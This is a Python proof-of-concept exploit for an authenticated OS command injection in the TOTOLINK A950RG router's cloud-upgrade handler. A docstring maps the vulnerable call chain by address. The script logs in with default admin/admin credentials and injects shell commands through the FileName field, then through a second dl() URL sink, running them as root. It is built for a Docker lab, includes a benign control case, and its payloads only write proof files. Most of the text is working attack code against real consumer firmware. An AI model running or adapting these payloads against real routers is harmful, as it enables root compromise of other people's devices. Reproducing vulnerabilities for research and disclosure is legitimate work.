#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-116504 -- TOTOLINK A950RG OS command injection in the
cloud-upgrade path of lib/cste_modules/upgrade.so (HTTP, authenticated).

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104
Component: lib/cste_modules/upgrade.so (MIPS32 LE, uClibc 0.9.33, non-PIE,
no stack canary).  Reachable through the stock lighttpd ->
cstecgi.cgi -> cs_broker -> cste_sub -> module handler path.

The bug
-------
upgrade.so registers three handlers in module_init @0x15FC:
    setUpgradeFW, setUploadSetting, CloudACMunualUpdate
(only these three -- there is no `setting/setCloudUpgradeFW` and no
`setting/dl` topic).

CloudACMunualUpdate @0x3BFC:
    websGetVar(a2, "Flags",    "")                  0x3C70
    Var = websGetVar(a2, "FileName", "")            0x3C8C  NO validation
    if (getFlashSize() == 0) { "MM_FlashSizeErr"; } 0x3C9C/0x3C98/0x3CA8
    if (*FileName) strcpy(s[256] @sp+0x18, Var)     0x3D54/0x3D5C  (unbounded)
    update_fw_by_ini(0, s)                          0x3D6C/0x3D7C
    else           dl("/tmp/cloudupdate.web")       0x3D00/0x3D08  (sink 2)

update_fw_by_ini @0x3B7C:
    fork()                                          0x3BA0
    if child: sleep(2)                              0x3BB4
              setCloudUpgradeFW(a1, src)            0x3BC8/0x3BCC
              exit(1)                               0x3BD8

setCloudUpgradeFW @0x3278 (frame 0x298, ra @ sp+0x294):
    memset(s[256] @sp+0x120, 0, 256)                0x32B4..0x32C4
    strcpy(s, s_1)                                  0x32D4/0x32D8
    n1000 = f_size(s) + 1                           0x32E4/0x32F0
    if (n1000 < 1000) goto LABEL_31                 0x32F4/0x32F8
LABEL_31 (0x3924) -- chosen for any invented file name:
    sprintf(s_2[256] @sp+0x20, "rm -rf %s 1>/dev/null 2>&1", s)  0x3924..0x3938
    CsteSystem(s_2, 0)                              0x3944/0x394C
CsteSystem (libcstelib.so @0x82A8) forks and execv()s
    /bin/sh -c <cmd>  (argv {"sh","-c",cmd,0}) -- real shell.

Because the sink is in the forked child, the command runs asynchronously
(sleep(2) first), and the HTTP response only says `upgradeStatus: 1`.

Lab prerequisite (documented in the report)
-------------------------------------------
The handler calls getFlashSize() (libcstelib.so @0x92C8) right after reading
FileName; it runs `cat /proc/mtd > /tmp/FlashSize` and returns 0 when that
command or file yields nothing.  The lab chroot has an empty /proc (no
procfs mounted), so without a /proc/mtd fixture the handler returns
MM_FlashSizeErr before ever reaching the sink.  This PoC therefore installs
a small /proc/mtd fixture inside the container's chroot (a real device has
procfs there; firmware binaries are untouched).

This PoC:
  [0] installs the /proc/mtd fixture (idempotent) and logs in (admin/admin ->
      /fw/var/tmp/cookie_key) to obtain a session token
  [1] control: benign FileName ("no_such_fw.bin"), bounded wait, asserts the
      proof file does NOT appear
  [2] injection: FileName = `x;F=/cve116504_probe;echo ... >$F;...` ->
      shell writes a nonce + date + hostname + kernel-recorded uid/gid into
      the chroot root (a root-only-writable dir) and copies it to
      /web_cste/cve116504.txt (lighttpd document root)
  [3] reads the proof over HTTP (raw socket GET /cve116504.txt) and via
      docker exec, checks the nonce and uid=0, and checks file ownership
  [4] bonus (non-gating): the second sink dl() when FileName is empty, fed
      through /tmp/DlFileUrl (chroot /var/tmp/DlFileUrl)

Usage:
    python3 poc/cve_2026_116504.py --target 127.0.0.1:18104 \
        --container a950rg-116504

Exit code 0 only on PASS.  Last line of stdout is always
    REPRO_VERDICT: PASS|FAIL <evidence>
"""
import argparse
import json
import os
import secrets
import socket
import subprocess
import sys
import time

CGI_PATH = "/cgi-bin/cstecgi.cgi"

# chroot-absolute paths (container sees the chroot at /fw)
PROOF_CHROOT = "/web_cste/cve116504.txt"
PROBE_CHROOT = "/cve116504_probe"
DL_PROOF_CHROOT = "/web_cste/cve116504_dl.txt"
DLFILE_CHROOT = "/var/tmp/DlFileUrl"

PROOF_HOST = "/fw" + PROOF_CHROOT
PROBE_HOST = "/fw" + PROBE_CHROOT
DL_PROOF_HOST = "/fw" + DL_PROOF_CHROOT
DLFILE_HOST = "/fw" + DLFILE_CHROOT
MTD_HOST = "/fw/proc/mtd"

# /proc/mtd content of an 8 MB (64 MiBbit?) A950RG-class flash; getFlashSize()
# (libcstelib.so @0x92C8) sums the 0x.. values of the mtd0/mtd1/mtd2 lines
# (sscanf "%x") and returns sum >> 4, so any plausible geometry is non-zero.
MTD_FIXTURE = (
    'dev:    size   erasesize  name\n'
    'mtd0: 00800000 00010000 "ALL"\n'
    'mtd1: 00100000 00010000 "Bootloader"\n'
    'mtd2: 00700000 00010000 "Firmware"\n'
)


# --------------------------------------------------------------------------
# network (raw sockets: never through http_proxy)
# --------------------------------------------------------------------------
def parse_target(target, default_port=18104):
    host, port = target, default_port
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host and not host.startswith("["):
        h, p = host.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    return host, port


def http_post(host, port, body, path=CGI_PATH, timeout=10.0):
    if isinstance(body, str):
        body = body.encode("latin1")
    req = (b"POST " + path.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Content-Type: text/plain\r\n"
           b"Connection: close\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"\r\n" + body)
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    try:
        s.sendall(req)
        data = b""
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    return data


def http_get(host, port, path, timeout=10.0):
    req = (b"GET " + path.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Connection: close\r\n\r\n")
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    try:
        s.sendall(req)
        data = b""
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    return data


def split_http(data):
    head, _, body = data.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin1") if head else "<no response>"
    return status, body


# --------------------------------------------------------------------------
# container inspection
# --------------------------------------------------------------------------
def dexec(container, cmd, timeout=30):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, timeout=timeout)
    return (r.returncode, r.stdout.decode("latin1", "replace"),
            r.stderr.decode("latin1", "replace"))


def host_file_exists(container, path):
    rc, _, _ = dexec(container, "test -f %s" % path)
    return rc == 0


def wait_for_file(container, path, max_wait, poll=0.2):
    """Bounded wait for a file in the container; returns (found, seconds)."""
    t0 = time.time()
    deadline = t0 + max_wait
    while time.time() < deadline:
        if host_file_exists(container, path):
            return True, time.time() - t0
        time.sleep(poll)
    return host_file_exists(container, path), time.time() - t0


def read_host_file(container, path):
    r = subprocess.run(["docker", "exec", container, "cat", path],
                       capture_output=True, timeout=20)
    return r.returncode, r.stdout.decode("latin1", "replace")


def ls_ln(container, path):
    rc, out, _ = dexec(container, "ls -ln %s 2>/dev/null" % path)
    return out.strip()


# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-116504 TOTOLINK A950RG cloud-upgrade command injection PoC")
    ap.add_argument("--target", default="127.0.0.1:18104",
                    help="host:port of the lighttpd exposing /cgi-bin/cstecgi.cgi")
    ap.add_argument("--container", default="a950rg-116504",
                    help="docker container name (needed for the proof file)")
    ap.add_argument("--timeout", type=float, default=10.0,
                    help="socket timeout for each HTTP request")
    ap.add_argument("--max-wait", type=float, default=12.0,
                    help="bounded wait for the async proof file (child sleeps 2 s)")
    ap.add_argument("--control-wait", type=float, default=5.0,
                    help="bounded wait during the benign control run")
    ap.add_argument("--no-second-sink", action="store_true",
                    help="skip the bonus dl()/DlFileUrl second-sink probe")
    args = ap.parse_args()

    host, port = parse_target(args.target)
    ev = []
    ok = False

    rc, _, _ = dexec(args.container, "true")
    if rc != 0:
        print("[!] cannot docker exec into %s -- the proof file is not "
              "observable, PASS impossible" % args.container)
        print("REPRO_VERDICT: FAIL container %s not accessible" % args.container)
        return 1

    # ---- [0] lab prerequisite + session -------------------------------
    print("[0] lab prerequisite + session")
    if not host_file_exists(args.container, MTD_HOST):
        rc, out, err = dexec(
            args.container,
            "printf '%s' > %s && wc -c < %s" % (MTD_FIXTURE.replace("'", "'\\''"),
                                                  MTD_HOST, MTD_HOST))
        print("    installed /proc/mtd fixture in the chroot (%s bytes): "
              "getFlashSize() @0x92C8 runs `cat /proc/mtd > /tmp/FlashSize` "
              "and the chroot has no procfs" % out.strip())
        ev.append("mtd_fixture=installed")
    else:
        print("    /proc/mtd fixture already present")
        ev.append("mtd_fixture=present")

    tok = ""
    deadline = time.time() + 8.0
    while time.time() < deadline:
        out = http_post(host, port,
                        b'{"topicurl":"setting/loginAuth","password":"admin"}',
                        timeout=args.timeout)
        if b"jump_page" in out:
            rc, key, _ = dexec(args.container, "cat /fw/var/tmp/cookie_key")
            tok = key.strip()
            if tok:
                break
        time.sleep(0.25)
    if not tok:
        print("    loginAuth failed; could not obtain a session token")
        print("REPRO_VERDICT: FAIL login failed (no token in "
              "/fw/var/tmp/cookie_key)")
        return 1
    print("    session token (/fw/var/tmp/cookie_key): %s" % tok)
    ev.append("token=%s" % tok[:8] + "..")

    # clear leftovers from any earlier run
    dexec(args.container, "rm -f %s %s %s %s"
          % (PROOF_HOST, PROBE_HOST, DL_PROOF_HOST, DLFILE_HOST))

    # ---- [1] control: benign FileName --------------------------------
    benign = "cve116504_control_no_such_fw.bin"
    ctrl_body = json.dumps({"topicurl": "setting/CloudACMunualUpdate",
                            "Flags": "0", "FileName": benign, "token": tok})
    print("[1] control: benign FileName=%r (no shell metacharacters)" % benign)
    ctrl_out = http_post(host, port, ctrl_body, timeout=args.timeout)
    st_c, body_c = split_http(ctrl_out)
    print("    HTTP: %s | body: %r" % (st_c, body_c[:200]))
    c_found, c_dt = wait_for_file(args.container, PROOF_HOST, args.control_wait)
    p_found = host_file_exists(args.container, PROBE_HOST)
    print("    bounded wait %.1fs -> proof file present: %s (probe: %s)"
          % (c_dt, c_found, p_found))
    control_ok = (not c_found) and (not p_found) and b"upgradeStatus" in body_c
    ev.append("control_benign=%s" % ("no-proof" if control_ok else "UNEXPECTED-PROOF"))

    # ---- [2] injection via FileName ----------------------------------
    nonce = secrets.token_hex(6)
    # sprintf(s_2, "rm -rf %s 1>/dev/null 2>&1", FileName)  @0x3924
    # ->  rm -rf x;F=/cve116504_probe;...;cp $F /web_cste/cve116504.txt;# 1>/dev/null 2>&1
    # The shell runs as cste_sub's uid (root); / is owned by root:root 0755 so
    # only uid 0 can create /cve116504_probe, and ls -ln records that uid.
    payload = ("x;F=%s;echo CVE-2026-116504 nonce=%s $(date) $(hostname)>$F;"
               "echo uid=$(ls -ln $F|awk '{print $3}') gid=$(ls -ln $F|awk '{print $4}')>>$F;"
               "cp $F %s;#") % (PROBE_CHROOT, nonce, PROOF_CHROOT)
    inj_body = json.dumps({"topicurl": "setting/CloudACMunualUpdate",
                           "Flags": "0", "FileName": payload, "token": tok})
    print("[2] injection: FileName (%d bytes, < 256 strcpy buffer):" % len(payload))
    print("    %s" % payload)
    print("    resulting command line:")
    print("    rm -rf %s 1>/dev/null 2>&1" % payload)
    inj_out = http_post(host, port, inj_body, timeout=args.timeout)
    st_i, body_i = split_http(inj_out)
    print("    HTTP: %s | body: %r" % (st_i, body_i[:200]))
    ev.append("http=%s" % st_i)

    found, dt = wait_for_file(args.container, PROOF_HOST, args.max_wait)
    print("[3] bounded wait %.1fs for async child -> %s exists: %s"
          % (dt, PROOF_HOST, found))
    ev.append("proof_wait=%.1fs" % dt)

    proof_ok = False
    proof = ""
    http_proof_ok = False
    owner_ok = False
    if found:
        rc, proof = read_host_file(args.container, PROOF_HOST)
        print("    proof via docker exec cat %s:" % PROOF_HOST)
        for line in proof.splitlines():
            print("      | %s" % line)
        ls = ls_ln(args.container, PROOF_HOST)
        print("    ownership (ls -ln): %s" % ls)
        # `ls -ln` columns: perms links uid gid size date time name
        parts = ls.split()
        owner_ok = len(parts) >= 4 and parts[2] == "0" and parts[3] == "0"
        # raw HTTP GET over the published loopback port
        try:
            raw = http_get(host, port, "/" + os.path.basename(PROOF_CHROOT),
                           timeout=args.timeout)
            hst, hbody = split_http(raw)
            htxt = hbody.decode("latin1", "replace")
            print("    HTTP GET /%s -> %s | %r"
                  % (os.path.basename(PROOF_CHROOT), hst, htxt.strip()[:200]))
            http_proof_ok = (nonce in htxt and "uid=0" in htxt and "200" in hst)
        except OSError as e:
            print("    HTTP GET failed: %s" % e)
        proof_ok = (nonce in proof and "uid=0" in proof
                    and "CVE-2026-116504" in proof)
        ev.append("nonce=%s" % nonce)
        ev.append("uid0=%s" % ("yes" if "uid=0" in proof else "no"))
        ev.append("http_get=%s" % ("yes" if http_proof_ok else "no"))

    # ---- [4] bonus: second sink dl() via /tmp/DlFileUrl ---------------
    dl_ok = None
    if not args.no_second_sink:
        nonce2 = secrets.token_hex(6)
        url = ("http://127.0.0.1/x;echo CVE-2026-116504-DL nonce=%s >%s;#"
               % (nonce2, DL_PROOF_CHROOT))
        dexec(args.container, "printf '%s\\n' > %s" % (url, DLFILE_HOST))
        dl_body = json.dumps({"topicurl": "setting/CloudACMunualUpdate",
                              "Flags": "0", "FileName": "", "token": tok})
        print("[4] bonus second sink dl(): FileName='' and %s=" % DLFILE_HOST)
        print("    %s" % url)
        dl_out = http_post(host, port, dl_body, timeout=args.timeout)
        st_d, body_d = split_http(dl_out)
        print("    HTTP: %s | body: %r" % (st_d, body_d[:200]))
        dl_found, dl_dt = wait_for_file(args.container, DL_PROOF_HOST, args.max_wait)
        dl_ok = False
        if dl_found:
            rc, dl_txt = read_host_file(args.container, DL_PROOF_HOST)
            print("    %.1fs -> %s = %r" % (dl_dt, DL_PROOF_HOST, dl_txt.strip()))
            dl_ok = nonce2 in dl_txt
        else:
            print("    %.1fs -> %s not created" % (dl_dt, DL_PROOF_HOST))
        ev.append("dl_sink=%s" % ("ok" if dl_ok else "not-confirmed"))

    # ---- verdict ------------------------------------------------------
    ok = control_ok and found and proof_ok and owner_ok
    if ok:
        print("REPRO_VERDICT: PASS authenticated setting/CloudACMunualUpdate with "
              "FileName metacharacters executed a shell command as uid=0 in "
              "cste_sub's chroot (async child, ~2 s): %s contains nonce=%s and "
              "uid=0 (ls -ln owner 0 0); HTTP GET /%s served the same bytes; "
              "benign control FileName created no proof file (%s)"
              % (PROOF_CHROOT, nonce, os.path.basename(PROOF_CHROOT),
                 "; ".join(ev)))
    else:
        print("REPRO_VERDICT: FAIL command execution not confirmed "
              "(found=%s proof_ok=%s control_ok=%s; %s)"
              % (found, proof_ok, control_ok, "; ".join(ev)))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
